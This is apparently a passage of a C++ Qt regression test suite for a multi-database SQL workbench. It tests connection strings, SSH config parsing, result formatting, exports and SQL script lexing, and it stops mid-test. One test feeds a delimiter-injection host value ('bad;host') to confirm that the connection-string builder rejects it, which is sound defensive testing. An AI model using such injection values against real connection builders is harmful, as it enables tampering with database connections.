#include "application_settings.hpp"
#include "cell_inspector_drawer.hpp"
#include "connection_categories.hpp"
#include "connection_controller.hpp"
#include "connection_dialog.hpp"
#include "connection_options_editor.hpp"
#include "data_compare_pane.hpp"
#include "data_pane.hpp"
#include "editor.hpp"
#include <QContextMenuEvent>
#include <QMenu>
#include "editor_completion.hpp"
#include "editor_diagnostics.hpp"
#include "estimated_plan_view.hpp"
#include "export_paths.hpp"
#include "import_wizard_dialog.hpp"
#include "navigation_pane.hpp"
#include "quick_jump_dialog.hpp"
#include "query_pane.hpp"
#include "redis_browser_pane.hpp"
#include "result_grid.hpp"
#include "result_model.hpp"
#include "schema_compare_pane.hpp"
#include "source_pane.hpp"
#include "table_pane.hpp"
#include "sqlite_fixture.hpp"
#include "ui_i18n_filter.hpp"
#include "workspace_tabs.hpp"
#include "quesail/agent_access.hpp"
#include "quesail/i18n.hpp"
#include "quesail/agent_management.hpp"
#include "quesail/ai_profiles.hpp"
#include "quesail/analytical_jdbc.hpp"
#include "quesail/auto_updater.hpp"
#include "quesail/automation_pipeline.hpp"
#include "quesail/background_tasks.hpp"
#include "quesail/bigquery.hpp"
#include "quesail/catalog.hpp"
#include "quesail/chart_model.hpp"
#include "quesail/clickhouse_database_export.hpp"
#include "quesail/cloud_auth.hpp"
#include "quesail/cockroach_schema_export.hpp"
#include "quesail/connection_archive.hpp"
#include "quesail/connection_options.hpp"
#include "quesail/consul_commands.hpp"
#include "quesail/cql_values.hpp"
#include "quesail/credentials.hpp"
#include "quesail/dameng_schema_export.hpp"
#include "quesail/data_compare.hpp"
#include "quesail/data_edit.hpp"
#include "quesail/data_generation.hpp"
#include "quesail/data_transfer.hpp"
#include "quesail/database.hpp"
#include "quesail/database_sql.hpp"
#include "quesail/database_tools.hpp"
#include "quesail/databricks_catalog.hpp"
#include "quesail/db2_schema_export.hpp"
#include "quesail/db_monitor.hpp"
#include "quesail/document_commands.hpp"
#include "quesail/duckdb_schema_export.hpp"
#include "quesail/dynamodb.hpp"
#include "quesail/er_model.hpp"
#include "quesail/er_svg_export.hpp"
#include "quesail/estimated_plan.hpp"
#include "quesail/firebird_schema_export.hpp"
#include "quesail/fk_navigation.hpp"
#include "quesail/grid_analytics.hpp"
#include "quesail/hana.hpp"
#include "quesail/hive_catalog.hpp"
#include "quesail/http_documents.hpp"
#include "quesail/http_services.hpp"
#include "quesail/http_tunnel.hpp"
#include "quesail/informix.hpp"
#include "quesail/intersystems.hpp"
#include "quesail/k8s_ldap_tools.hpp"
#include "quesail/kafka_commands.hpp"
#include "quesail/keymap_presets.hpp"
#include "quesail/local_file_analytics.hpp"
#include "quesail/local_store.hpp"
#include "quesail/manual_jdbc_profiles.hpp"
#include "quesail/metadata_cache.hpp"
#include "quesail/mqtt_commands.hpp"
#include "quesail/mysql_accounts.hpp"
#include "quesail/mysql_trigger_design.hpp"
#include "quesail/nacos_commands.hpp"
#include "quesail/namespace_design.hpp"
#include "quesail/nats_commands.hpp"
#include "quesail/navigation_display.hpp"
#include "quesail/neo4j.hpp"
#include "quesail/node_actions.hpp"
#include "quesail/object_dependencies.hpp"
#include "quesail/oceanbase_dump.hpp"
#include "quesail/olap_workbench.hpp"
#include "quesail/oracle_schema_export.hpp"
#include "quesail/package_design.hpp"
#include "quesail/pgwire_export.hpp"
#include "quesail/pii_masking.hpp"
#include "quesail/postgres_materialized_view.hpp"
#include "quesail/postgres_routine.hpp"
#include "quesail/profile_store.hpp"
#include "quesail/query_analysis.hpp"
#include "quesail/query_context.hpp"
#include "quesail/query_data_source.hpp"
#include "quesail/query_history.hpp"
#include "quesail/query_parameters.hpp"
#include "quesail/query_plan.hpp"
#include "quesail/query_safety.hpp"
#include "quesail/query_service.hpp"
#include "quesail/query_snippets.hpp"
#include "quesail/rabbitmq_commands.hpp"
#include "quesail/redis_commands.hpp"
#include "quesail/redshift_catalog.hpp"
#include "quesail/remote_sqlite.hpp"
#include "quesail/result_export.hpp"
#include "quesail/result_filter.hpp"
#include "quesail/routine_design.hpp"
#include "quesail/scheduled_jobs.hpp"
#include "quesail/schema_compare.hpp"
#include "quesail/script_document.hpp"
#include "quesail/sequence_design.hpp"
#include "quesail/server_accounts.hpp"
#include "quesail/snowflake_catalog.hpp"
#include "quesail/source_design.hpp"
#include "quesail/sql/compiler/compiler.hpp"
#include "quesail/sql/compiler/completion.hpp"
#include "quesail/sql/compiler/formatter.hpp"
#include "quesail/sql_editor_helpers.hpp"
#include "quesail/sql_file_task.hpp"
#include "quesail/sqlserver_schema_export.hpp"
#include "quesail/ssh_session.hpp"
#include "quesail/ssh_tunnel.hpp"
#include "quesail/table_actions.hpp"
#include "quesail/table_design.hpp"
#include "quesail/tablespaces.hpp"
#include "quesail/tdengine.hpp"
#include "quesail/third_party_import.hpp"
#include "quesail/team_sync.hpp"
#include "quesail/timescale_design.hpp"
#include "quesail/trigger_design.hpp"
#include "quesail/types.hpp"
#include "quesail/ui_theme.hpp"
#include "quesail/vector_service.hpp"
#include "quesail/view_design.hpp"
#include "quesail/visual_query_builder.hpp"
#include "quesail/xlsx_codec.hpp"
#include "quesail/zookeeper_commands.hpp"
#include "../src/core/ai_protocol.hpp"
#include "../src/drivers/http_json.hpp"

#include <QApplication>
#include <QClipboard>
#include <QColor>
#include <QDate>
#include <QDateTime>
#include <QDir>
#include <QFile>
#include <QHeaderView>
#include <QImage>
#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QLabel>
#include <QLineEdit>
#include <QMouseEvent>
#include <QNetworkRequest>
#include <QScopeGuard>
#include <QScopedPointer>
#include <QSettings>
#include <QTreeWidget>
#include <QStandardItemModel>
#include "editor_completion_popup.hpp"
#include <QTabBar>
#include <QTableView>
#include <QTableWidget>
#include <QTemporaryDir>
#include <QTime>
#include <QToolButton>
#include <QTreeWidget>
#include <QWheelEvent>
#include <QtEndian>
#include <QtTest>

#include <algorithm>
#include <cstring>
#include <limits>
#include <stdexcept>

class WorkbenchRegressionTest final : public QObject {
    Q_OBJECT

private slots:
    void testMetadataSchemaTableSearch();
    void testSqlServerAuthModes();
    void testOpenSshIncludeExpansion();
    void testResultModelTypeColorsAndUnixTimestamp();
    void testSqlCodeScreenshotRendering();
    void testCsvCommaQuoting();
    void testXlsxDecimalAndLeadingZeros();
    void testPostgresDateCastAndCteCompletion();
    void testSqlBlockPairs();
    void testSqlServerTokenSelection();
    void testDesktopCompletionScope();
    void testNamedSqlFolds();
    void testCommentedQueryResultSelection();
    void testSelectedSqlLineBreaks();
    void testCurrentStatementTerminator();
    void testInterSystemsStatementBoundary();
    void testCurrentStatementClientCommands();
    void testStatementAtLineEnd();
    void testDashedRelationCompletion();
    void testClientParameterCompletion();
    void testTargetColumnComments();
    void testSnippetCompletionTabStops();
    void testScopedCompletionComments();
    void testSnippetReplacementBoundaries();
    void testCompletionPopupKeys();
    void testCompletionOverlayLifetime();
    void testCompletionKeywordCase();
    void testCompletionBomOffsets();
    void testCompletionBeforeClause();
    void testCompletionPrefixTriggers();
    void testManualF6Completion();
    void testAutomaticAliasEnter();
    void testQualifiedStarCompletion();
    void testQuotedValueDragSelection();
    void testPostgresCompletionNavigation();
    void testViewDefinitionNavigation();
    void testSqlFileDirectiveLexing();
    void testLongFailedSqlExport();
    void testQualifiedCatalogCompletion();
    void testDesktopCatalogCompletion();
    void testEditorSyntaxLocations();
    void testSqlServerRoutineCompletion();
    void testSqlServerDatabaseDiagnostics();
    void testDialectQueryCatalogDiagnostics();
    void testMigrationBigintPreservation();
    void testSprintACloudAuthSnowflakeAndProxy();
    void testSprintB1NavigationDisplayAndClone();
    void testSprintB2SqlEditorHelpers();
    void testInsertProjectionPairs();
    void testInsertStatusAfterDiagnostics();
    void testSprintCDamengVarcharAndOracleRowId();
    void testSprintDAiTemperatureAndGridEnhancements();
    void testSprintEGridCommentsDdlGuardAndMinimalQuoting();
    void testSprintFTransferMappingTriggersAndOutline();
    void testSprintGKerberosMysqlWslAndTeamSyncRemote();
    void testSprintHImportPreviewCompileErrorsAndFuzzyJump();
    void testSprintIMcpMaskingFkJumpCopyPasteJsonTreeAndEmacs();
    void testSprintIBugRegressions();
    void testSprintJUuidInvisibleCharsHoverImportIgnoreAndMultiSql();
    void testSprintJBugRegressions();
    void testSprintKInListCommentTabsDmyDateAndFailedSqlExport();
    void testSprintKBugRegressions();
    void testSprintLSourceSaveAlterCopyTabPrefixPlanColorAndF12();
    void testSprintLBugRegressions();
    void testSprintMNavSearchAliasRenameDiffHtmlAndRedisCollapse();
    void testSprintMBugRegressions();
    void testSprintNFilterDefaultsInlineCommentsDdlModeHighlightAndDiff();
    void testSprintNBugRegressions();
    void testSprintOMultiSqlProgressHighlightFreqFavoritesXlsxAndJdbcProps();
    void testSprintOBugFixesAndRegressions();
    void testSprintPFeatures();
    void testSprintPBugFixesAndRegressions();
    void testSprintQFeatures();
    void testSprintQBugFixesAndRegressions();
    void testSprintRFeatures();
    void testSprintRBugFixesAndRegressions();
    void testSprintSFeatures();
    void testSprintSBugFixesAndRegressions();
    void testSprintTFeatures();
    void testSprintTBugFixesAndRegressions();
    void testSprintUFeatures();
    void testSprintUBugFixesAndRegressions();
    void testSprintVFeatures();
    void testSprintVBugFixesAndRegressions();
    void testSprintWFeatures();
    void testSprintWBugFixesAndRegressions();
    void testSprintXFeatures();
    void testSprintXBugFixesAndRegressions();
    void testSprintYFeatures();
    void testSprintYBugFixesAndRegressions();
    void testSprintZFeatures();
    void testSprintZBugFixesAndRegressions();
    void testSprintAAFeatures();
    void testSprintAABugFixesAndRegressions();
    void testSprintABFeatures();
    void testSprintABBugFixesAndRegressions();
    void testSprintACFeatures();
    void testSprintACBugFixesAndRegressions();
    void testSprintADFeatures();
    void testSprintADBugFixesAndRegressions();
    void testSprintAEFeatures();
    void testSprintAEBugFixesAndRegressions();
    void testSprintAFFeatures();
    void testSprintAFBugFixesAndRegressions();
    void testSprintAGFeatures();
    void testSprintAGBugFixesAndRegressions();
    void testSprintAHFeatures();
    void testSprintAHBugFixesAndRegressions();
    void testSprintAIFeatures();
    void testSprintAIBugFixesAndRegressions();
    void testSprintAJFeatures();
    void testSprintAJBugFixesAndRegressions();
    void testSprintAKFeatures();
    void testSprintAKBugFixesAndRegressions();
    void testSprintALFeatures();
    void testSprintALBugFixesAndRegressions();
    void testSprintAMFeatures();
    void testSprintAMBugFixesAndRegressions();
    void testSprintANFeatures();
    void testSprintANBugFixesAndRegressions();
    void testSprintAOFeatures();
    void testSprintAOBugFixesAndRegressions();
    void testSprintAPFeatures();
    void testSprintAPBugFixesAndRegressions();
    void testSprintAQFeatures();
    void testSprintAQBugFixesAndRegressions();
    void testSprintARFeatures();
    void testSprintARBugFixesAndRegressions();
    void testSprintASFeatures();
    void testSprintASBugFixesAndRegressions();
    void testSprintATFeatures();
    void testSprintATBugFixesAndRegressions();
    void testSprintAUFeatures();
    void testSprintAUBugFixesAndRegressions();
    void testSprintAVFeatures();
    void testSprintAVBugFixesAndRegressions();
    void testSprintAWFeatures();
    void testSprintAWBugFixesAndRegressions();
    void testSprintAXFeatures();
    void testSprintAXBugFixesAndRegressions();
    void testSprintAYFeatures();
    void testSprintAYBugFixesAndRegressions();
    void testSprintAZFeatures();
    void testSprintAZBugFixesAndRegressions();
    void testSprintBAFeatures();
    void testSprintBABugFixesAndRegressions();
    void testSprintBBFeatures();
    void testSprintBBBugFixesAndRegressions();
    void testSprintBCFeatures();
    void testSprintBCBugFixesAndRegressions();
    void testSprintBDFeatures();
    void testSprintBDBugFixesAndRegressions();
    void testSprintBEFeatures();
    void testSprintBEBugFixesAndRegressions();
    void testSprintBFFeatures();
    void testSprintBFBugFixesAndRegressions();
    void testSprintBGFeatures();
    void testSprintBGBugFixesAndRegressions();
    void testSprintBHFeatures();
    void testSprintBHBugFixesAndRegressions();
    void testSprintBIFeatures();
    void testSprintBIBugFixesAndRegressions();
    void testSprintBJFeatures();
    void testSprintBJBugFixesAndRegressions();
    void testSprintBKFeatures();
    void testSprintBKBugFixesAndRegressions();
    void testSprintBLFeatures();
    void testSprintBLBugFixesAndRegressions();
    void testSprintBMFeatures();
    void testSprintBMBugFixesAndRegressions();
    void testSprintBNFeatures();
    void testSprintBNBugFixesAndRegressions();
    void testSprintBOFeatures();
    void testSprintBOBugFixesAndRegressions();
    void testSprintBPFeatures();
    void testSprintBPBugFixesAndRegressions();
    void testSprintBQFeatures();
    void testSprintBQBugFixesAndRegressions();
    void testSprintBRFeatures();
    void testSprintBRBugFixesAndRegressions();
    void testSprintBSFeatures();
    void testSprintBSBugFixesAndRegressions();
    void testSprintBTFeatures();
    void testSprintBTBugFixesAndRegressions();
    void testSprintBUFeatures();
    void testSprintBUBugFixesAndRegressions();
    void testSprintBVFeatures();
    void testSprintBVBugFixesAndRegressions();
    void testSprintBWFeatures();
    void testSprintBWBugFixesAndRegressions();
    void testDamengLiveDiagnosticsAndInsertHelperFastPath();
    void testQueryResultViewingAndEditingParity();
};

void WorkbenchRegressionTest::testMetadataSchemaTableSearch() {
    QTemporaryDir dir;
    QVERIFY(dir.isValid());
    quesail::MetadataStore store(dir.filePath("metadata.sqlite"));

    quesail::MetadataSnapshot snap;
    snap.key = QStringLiteral("p1|mydb|order");
    snap.profileId = QStringLiteral("p1");
    snap.identity = QStringLiteral("id1");
    snap.database = QStringLiteral("mydb");
    snap.schema = QStringLiteral("order");
    snap.driver = quesail::DatabaseKind::PostgreSQL;
    snap.refreshedMs = QDateTime::currentMSecsSinceEpoch();
    snap.verified = true;
    snap.tablesComplete = true;
    snap.columnsComplete = true;

    quesail::MetadataObject tbl1;
    tbl1.key = QStringLiteral("order.order_info");
    tbl1.kind = QStringLiteral("table");
    tbl1.database = QStringLiteral("mydb");
    tbl1.schema = QStringLiteral("order");
    tbl1.name = QStringLiteral("order_info");
    tbl1.columns = {
        {QStringLiteral("id"), QStringLiteral("bigint"), {}, 1},
        {QStringLiteral("user_id"), QStringLiteral("bigint"), {}, 2},
    };
    snap.objects.append(tbl1);

    quesail::MetadataObject tbl2;
    tbl2.key = QStringLiteral("archive.order_info");
    tbl2.kind = QStringLiteral("table");
    tbl2.database = QStringLiteral("mydb");
    tbl2.schema = QStringLiteral("archive");
    tbl2.name = QStringLiteral("order_info");
    tbl2.columns = {{QStringLiteral("id"), QStringLiteral("bigint"), {}, 1}};
    snap.objects.append(tbl2);

    store.replace(snap);

    const auto bySchemaTable = store.searchObjectNames("p1", "id1", "order.order_info", 20);
    QCOMPARE(bySchemaTable.size(), 1);
    QCOMPARE(bySchemaTable.first().schema, QStringLiteral("order"));
    QCOMPARE(bySchemaTable.first().name, QStringLiteral("order_info"));

    const auto byDbSchemaTable = store.searchObjectNames("p1", "id1", "mydb.archive.order_info", 20);
    QCOMPARE(byDbSchemaTable.size(), 1);
    QCOMPARE(byDbSchemaTable.first().schema, QStringLiteral("archive"));

    const auto byName = store.searchObjectNames("p1", "id1", "order_info", 20);
    QCOMPARE(byName.size(), 2);

    const auto byTableCol = store.searchObjectNames("p1", "id1", "order_info.user_id", 20);
    QCOMPARE(byTableCol.size(), 1);
    QCOMPARE(byTableCol.first().kind, QStringLiteral("column"));
    QCOMPARE(byTableCol.first().name, QStringLiteral("user_id"));
    QCOMPARE(byTableCol.first().parent, QStringLiteral("order_info"));
}

void WorkbenchRegressionTest::testSqlServerAuthModes() {
    quesail::ConnectionProfile p;
    p.driver = quesail::DatabaseKind::SQLServer;
    p.host = QStringLiteral("sql.corp.local");
    p.port = 1433;
    p.database = QStringLiteral("Orders");
    p.user = QStringLiteral("alice");
    p.password = QStringLiteral("secret");
    p.tls = true;
    p.ssl.verification = quesail::SslVerification::Identity;

    p.advanced.sqlServerAuthMode = quesail::SqlServerAuthMode::SqlPassword;
    QVERIFY(!quesail::sqlServerUsesExternalAuth(p));
    const QString sqlPwd = quesail::buildSqlServerOdbcConnectionString(p, QStringLiteral("ODBC Driver 18 for SQL Server"));
    QVERIFY(sqlPwd.contains(QStringLiteral(";UID={alice};PWD={secret};")));

    p.advanced.sqlServerAuthMode = quesail::SqlServerAuthMode::WindowsIntegrated;
    QVERIFY(quesail::sqlServerUsesExternalAuth(p));
    const QString winAuth = quesail::buildSqlServerOdbcConnectionString(p, QStringLiteral("ODBC Driver 18 for SQL Server"));
    QVERIFY(winAuth.contains(QStringLiteral(";Trusted_Connection=yes;")));
    QVERIFY(!winAuth.contains(QStringLiteral(";PWD=")));

    p.advanced.sqlServerAuthMode = quesail::SqlServerAuthMode::AzureEntraPassword;
    QVERIFY(!quesail::sqlServerUsesExternalAuth(p));
    const QString entraPwd = quesail::buildSqlServerOdbcConnectionString(p, QStringLiteral("ODBC Driver 18 for SQL Server"));
    QVERIFY(entraPwd.contains(QStringLiteral(";Authentication=ActiveDirectoryPassword;UID={alice};PWD={secret};")));

    p.advanced.sqlServerAuthMode = quesail::SqlServerAuthMode::AzureEntraInteractive;
    QVERIFY(quesail::sqlServerUsesExternalAuth(p));
    const QString entraInt = quesail::buildSqlServerOdbcConnectionString(p, QStringLiteral("ODBC Driver 18 for SQL Server"));
    QVERIFY(entraInt.contains(QStringLiteral(";Authentication=ActiveDirectoryInteractive;UID={alice};")));
    QVERIFY(!entraInt.contains(QStringLiteral(";PWD=")));

    p.advanced.sqlServerAuthMode = quesail::SqlServerAuthMode::AzureEntraDefault;
    p.user.clear();
    QVERIFY(quesail::sqlServerUsesExternalAuth(p));
    const QString entraDef = quesail::buildSqlServerOdbcConnectionString(p, QStringLiteral("ODBC Driver 18 for SQL Server"));
    QVERIFY(entraDef.contains(QStringLiteral(";Authentication=ActiveDirectoryDefault;")));
    QVERIFY(!entraDef.contains(QStringLiteral(";UID=")));

    // JSON roundtrip
    const QJsonObject json = quesail::connectionOptionsJson(p);
    quesail::ConnectionProfile restored;
    restored.driver = quesail::DatabaseKind::SQLServer;
    quesail::readConnectionOptions(restored, json);
    QCOMPARE(restored.advanced.sqlServerAuthMode, quesail::SqlServerAuthMode::AzureEntraDefault);

    // Reject delimiter injection in host
    p.host = QStringLiteral("bad;host");
    bool threw = false;
    try {
        (void)quesail::buildSqlServerOdbcConnectionString(p, QStringLiteral("ODBC Driver 18 for SQL Server"));
    } catch (const std::runtime_error &) {
        threw = true;
    }
    QVERIFY(threw);
}

void WorkbenchRegressionTest::testOpenSshIncludeExpansion() {
    QTemporaryDir dir;
    QVERIFY(dir.isValid());
    QVERIFY(QDir(dir.path()).mkpath(QStringLiteral("conf.d")));

    const QString inc1Path = dir.filePath(QStringLiteral("conf.d/01-prod.conf"));
    const QString inc2Path = dir.filePath(QStringLiteral("conf.d/02-loop.conf"));
    const QString mainPath = dir.filePath(QStringLiteral("config"));

    {
        QFile f(inc1Path);
        QVERIFY(f.open(QIODevice::WriteOnly));
        f.write("Host prod-db\n  HostName 10.10.1.5\n  User deploy\n  Port 2222\n");
    }
    {
        // Mutual include cycle back to 01-prod.conf should be safely guarded without infinite recursion.
        QFile f(inc2Path);
        QVERIFY(f.open(QIODevice::WriteOnly));
        f.write("Include 01-prod.conf\nHost staging-db\n  HostName 10.10.2.8\n  User ops\n");
    }
    const QByteArray mainCfg =
        "Include conf.d/*.conf\n"
        "Host jump-box\n"
        "  HostName 192.168.1.10\n"
        "  User admin\n";

    QStringList issues;
    const auto parsed = parseOpenSshConfigData(mainCfg, dir.path(), issues);
    QStringList names;
    for (const auto &c : parsed.connections)
        names << c.name;
    QVERIFY(names.contains(QStringLiteral("prod-db")));
    QVERIFY(names.contains(QStringLiteral("staging-db")));
    QVERIFY(names.contains(QStringLiteral("jump-box")));

    const auto prodIt = std::find_if(parsed.connections.cbegin(), parsed.connections.cend(), [](const auto &c) {
        return c.name == QLatin1String("prod-db");
    });
    QVERIFY(prodIt != parsed.connections.cend());
    QCOMPARE(prodIt->host, QStringLiteral("10.10.1.5"));
    QCOMPARE(prodIt->port, 2222);
    QCOMPARE(prodIt->user, QStringLiteral("deploy"));
    Q_UNUSED(mainPath);
}

void WorkbenchRegressionTest::testResultModelTypeColorsAndUnixTimestamp() {
    ResultModel model;
    quesail::QueryResult res;
    res.columns = {QStringLiteral("id"), QStringLiteral("ok"), QStringLiteral("raw"), QStringLiteral("created_at"), QStringLiteral("note")};
    res.columnTypes = {QStringLiteral("BIGINT"), QStringLiteral("BOOLEAN"), QStringLiteral("BLOB"), QStringLiteral("BIGINT"), QStringLiteral("VARCHAR")};
    res.rows = {
        {QVariant(qint64(42)), QVariant(true), QVariant(QByteArray("\x01\x02", 2)), QVariant(qint64(1700000000)), QVariant()},
        {QVariant(qint64(7)), QVariant(false), QVariant(QByteArray("\x03", 1)), QVariant(qint64(1700000100)), QVariant(QStringLiteral("2025-01-01 10:00:00"))},
    };
    model.setResult(res);

    // Type color-coding enabled by default
    QVERIFY(model.typeColorCodingEnabled());
    QVERIFY(model.data(model.index(0, 0), Qt::ForegroundRole).value<QColor>().isValid()); // int
    QVERIFY(model.data(model.index(0, 1), Qt::ForegroundRole).value<QColor>().isValid()); // bool
    QVERIFY(model.data(model.index(0, 2), Qt::ForegroundRole).value<QColor>().isValid()); // blob
    QVERIFY(model.data(model.index(0, 4), Qt::ForegroundRole).value<QColor>().isValid()); // null
    QVERIFY(model.data(model.index(1, 4), Qt::ForegroundRole).value<QColor>().isValid()); // temporal string

    // UnixSeconds formatting + raw value in tooltip
    model.setColumnFormat(3, ResultModel::ColumnDisplayFormat::UnixSeconds);
    const QString formattedSec = model.data(model.index(0, 3), Qt::DisplayRole).toString();
    const QString expectedSec = QDateTime::fromSecsSinceEpoch(1700000000).toString(QStringLiteral("yyyy-MM-dd HH:mm:ss"));
    QCOMPARE(formattedSec, expectedSec);
    QVERIFY(model.data(model.index(0, 3), Qt::ToolTipRole).toString().contains(QStringLiteral("1700000000")));

    // UnixMilliseconds formatting
    res.rows[0][3] = QVariant(qint64(1700000000123LL));
    model.setResultPreservingView(res);
    QCOMPARE(model.columnFormat(3), ResultModel::ColumnDisplayFormat::UnixSeconds);
    model.setColumnFormat(3, ResultModel::ColumnDisplayFormat::UnixMilliseconds);
    const QString expectedMs = QDateTime::fromMSecsSinceEpoch(1700000000123LL).toString(QStringLiteral("yyyy-MM-dd HH:mm:ss.zzz"));
    QCOMPARE(model.data(model.index(0, 3), Qt::DisplayRole).toString(), expectedMs);

    // Filter + sort preserved across setResultPreservingView
    model.setFilter(ResultModel::Filter{0, ResultModel::FilterOperator::Equals, QStringLiteral("42")});
    model.setSortColumn(0, Qt::DescendingOrder);
    QCOMPARE(model.rowCount(), 1);
    model.setResultPreservingView(res);
    QVERIFY(model.hasFilter());
    QCOMPARE(model.sortColumns().size(), 1);
    QCOMPARE(model.rowCount(), 1);
    QCOMPARE(model.data(model.index(0, 0), Qt::UserRole).toLongLong(), qint64(42));
}

void WorkbenchRegressionTest::testSqlCodeScreenshotRendering() {
    const QImage normal = renderSqlCodeScreenshot(
        QStringLiteral("SELECT id, name\nFROM orders\nWHERE created_at >= '2026-01-01';"),
        quesail::DatabaseKind::PostgreSQL, false);
    QVERIFY(!normal.isNull());
    QVERIFY(normal.width() > 300);
    QVERIFY(normal.height() > 80);

    QStringList manyLines;
    for (int i = 0; i < 160; ++i)
        manyLines << QStringLiteral("SELECT %1 AS col_%1;").arg(i);
    const QImage bounded = renderSqlCodeScreenshot(manyLines.join('\n'), quesail::DatabaseKind::MySQL, true);
    QVERIFY(!bounded.isNull());
    // Bounded to 120 lines + truncation banner, so height remains strictly bounded.
    QVERIFY(bounded.deviceIndependentSize().height() < 4000);
}

void WorkbenchRegressionTest::testCsvCommaQuoting() {
    // CSV export must quote fields containing commas, quotes, or newlines.
    quesail::QueryResult res;
    res.columns = {QStringLiteral("id"), QStringLiteral("note")};
    res.rows = {
        {1, QStringLiteral("hello, world")},
        {2, QStringLiteral("say \"hi\"")},
    };
    const QByteArray csv = quesail::exportResult(res, quesail::ResultExportFormat::Csv, quesail::DatabaseKind::MySQL);
    const QString text = QString::fromUtf8(csv);
    QVERIFY(text.contains(QStringLiteral("\"hello, world\"")));
    QVERIFY(text.contains(QStringLiteral("\"say \"\"hi\"\"\"")));
}

void WorkbenchRegressionTest::testXlsxDecimalAndLeadingZeros() {
    // XLSX export/import preserves decimals, leading zeros, Chinese, and NULL.
    QTemporaryDir dir;
    QVERIFY(dir.isValid());
    const QString path = dir.filePath(QStringLiteral("export.xlsx"));

    quesail::XlsxSheetData sheet;
    sheet.name = QStringLiteral("Data");
    sheet.columns = {QStringLiteral("code"), QStringLiteral("amount"), QStringLiteral("label"), QStringLiteral("empty")};
    sheet.rows = {
        {QStringLiteral("001234"), QStringLiteral("123456.78901234"), QStringLiteral("测试中文"), QVariant()},
    };
    const auto writeRes = quesail::writeXlsxFile(path, {sheet});
    QVERIFY2(writeRes.error.isEmpty(), qPrintable(writeRes.error));

    QVector<QVector<QVariant>> readRows;
    QVERIFY(quesail::streamXlsxRows(path, 0, [&](const QVector<QVariant> &row) {
        readRows.append(row);
        return true;
    }));
    QCOMPARE(readRows.size(), 2); // header + 1 data row
    QCOMPARE(readRows[1][0].toString(), QStringLiteral("001234"));
    QCOMPARE(readRows[1][1].toString(), QStringLiteral("123456.78901234"));
    QCOMPARE(readRows[1][2].toString(), QStringLiteral("测试中文"));
    QVERIFY(!readRows[1].value(3).isValid() || readRows[1].value(3).isNull());
}

void WorkbenchRegressionTest::testLongFailedSqlExport() {
    using namespace quesail;
    QTemporaryDir dir;
    QVERIFY(dir.isValid());
    ConnectionProfile profile;
    profile.id = "long-failed-export";
    profile.driver = DatabaseKind::SQLite;
    profile.database = dir.filePath("empty.sqlite");
    QFile db(profile.database);
    QVERIFY(db.open(QIODevice::WriteOnly));
    db.close();

    const QString statement = "INSERT INTO missing_table VALUES ('" + QString(262144, 'x') + "末尾;ok');";
    const auto bytes = statement.toUtf8();
    const std::string_view source(bytes.constData(), std::size_t(bytes.size()));
    const auto spans = sql::splitStatements(source, sql::Dialect::MySQL, {maxSqlTaskFileBytes, 2});
    QCOMPARE(spans.size(), std::size_t(1));
    const auto sqlText = sql::statementSource(source, spans.front(), sql::Dialect::MySQL);
    QVERIFY(sqlText.find("末尾;ok'") != std::string_view::npos);

    QFile file(dir.filePath("large.sql"));
    QVERIFY(file.open(QIODevice::WriteOnly));
    const auto script = bytes + QByteArray("\nSELECT * FROM missing_table;\n").repeated(1999) +
                        "SELECT * FROM last_missing;";
    QCOMPARE(file.write(script), qint64(script.size()));
    file.close();
    SqlFileTask request;
    request.files = {file.fileName()};
    request.continueOnError = true;
    const auto result = executeSqlFileTask(profile, request, {cancellation(), {}});
    QVERIFY(result.failedSqlExport.contains(statement));
    QVERIFY(result.failedSqlExport.contains("另有 1 条语句未导出"));
    QVERIFY(result.detail.contains("另有 1 条语句未导出"));
    QVERIFY(!result.failedSqlExport.contains("last_missing"));
    const auto report = formatFailedSqlExport({{"x\r\ny.sql", 1, "SELECT 1", "error"}});
    QVERIFY(!report.contains("\ny.sql"));
}

void WorkbenchRegressionTest::testSqlFileDirectiveLexing() {
    using namespace quesail;
    using D = sql::Dialect;
    QTemporaryDir dir;
    QVERIFY(dir.isValid());
    const auto write = [&](const QString &name, const QString &script) {
        QFile file(dir.filePath(name));
        QVERIFY(file.open(QIODevice::WriteOnly | QIODevice::Truncate));
        const auto bytes = script.toUtf8();
        QCOMPARE(file.write(bytes), qint64(bytes.size()));
    };
    const QString leaf = "SELECT 2 FROM dual;";
    write("leaf.sql", leaf);
    const QVector<QPair<D, QString>> cases{
        {D::Oracle, "SELECT nq'[don't\nPROMPT literal\n@missing.sql\nSET ECHO OFF\n]' FROM dual;"},
        {D::Oracle, "SELECT q'!a'b\nREM data\n@@missing.sql\n!' FROM dual;"},
        {D::Oracle, "SELECT \"a\"\"b\nSPOOL literal\n@missing.sql\n\" FROM dual;"},
        {D::Oracle, "UPDATE flags\nSET feedback = 'yes'\nWHERE id=1;"},
        {D::PostgreSQL, "DO $body$\nBEGIN\nPROMPT inside\n\\ir missing.sql\nEND\n$body$;"},
        {D::PostgreSQL, "/* outer /* inner */\n\\i missing.sql\nSET VERIFY OFF\n*/\nSELECT 1;"},
        {D::MySQL, "SELECT 'it\\'s\nSOURCE missing.sql;\nmore';"},
        {D::MySQL, "SELECT `odd\n\\. missing.sql\nname` FROM t;"},
        {D::SQLServer, "SELECT [quoted]]\n@missing.sql\nname] FROM t;"}
    };
    for (const auto &entry : cases) {
        const auto script = QStringLiteral("PROMPT don't parse this as SQL\n") + entry.second + "\nPROMPT done\n";
        QStringList prompts;
        const auto stripped = stripOracleSqlPlusDirectives(script, &prompts, entry.first);
        QCOMPARE(stripped, "\n" + entry.second + "\n\n");
        QCOMPARE(prompts, QStringList({"don't parse this as SQL", "done"}));
        SqlFileIncludeOptions options;
        options.dialect = entry.first;
        options.sqlPlusDirectives = true;
        write("root.sql", script + "@leaf.sql\n");
        const auto result = expandSqlFileIncludes(dir.filePath("root.sql"), {}, options);
        QCOMPARE(result.includedFiles.size(), 1);
        QCOMPARE(result.sql, script + leaf + "\n");
    }
    QCOMPARE(stripOracleSqlPlusDirectives("SET DEFINE OFF\r\nSELECT 1 FROM dual;\r\n"),
             QString("\r\nSELECT 1 FROM dual;\r\n"));
    write("child.sql", "\\ir leaf.sql\n");
    write("root.sql", "SOURCE child.sql;\n");
    QCOMPARE(expandSqlFileIncludes(dir.filePath("root.sql")).sql, leaf + "\n\n");
    write("child.sql", "@root.sql\n");
    QVERIFY_THROWS_EXCEPTION(std::runtime_error, expandSqlFileIncludes(dir.filePath("root.sql")));
}

void WorkbenchRegressionTest::testViewDefinitionNavigation() {
    using namespace quesail;
    SqlEditor editor;
    auto snapshot = std::make_shared<MetadataSnapshot>();
    snapshot->driver = DatabaseKind::SQLServer;
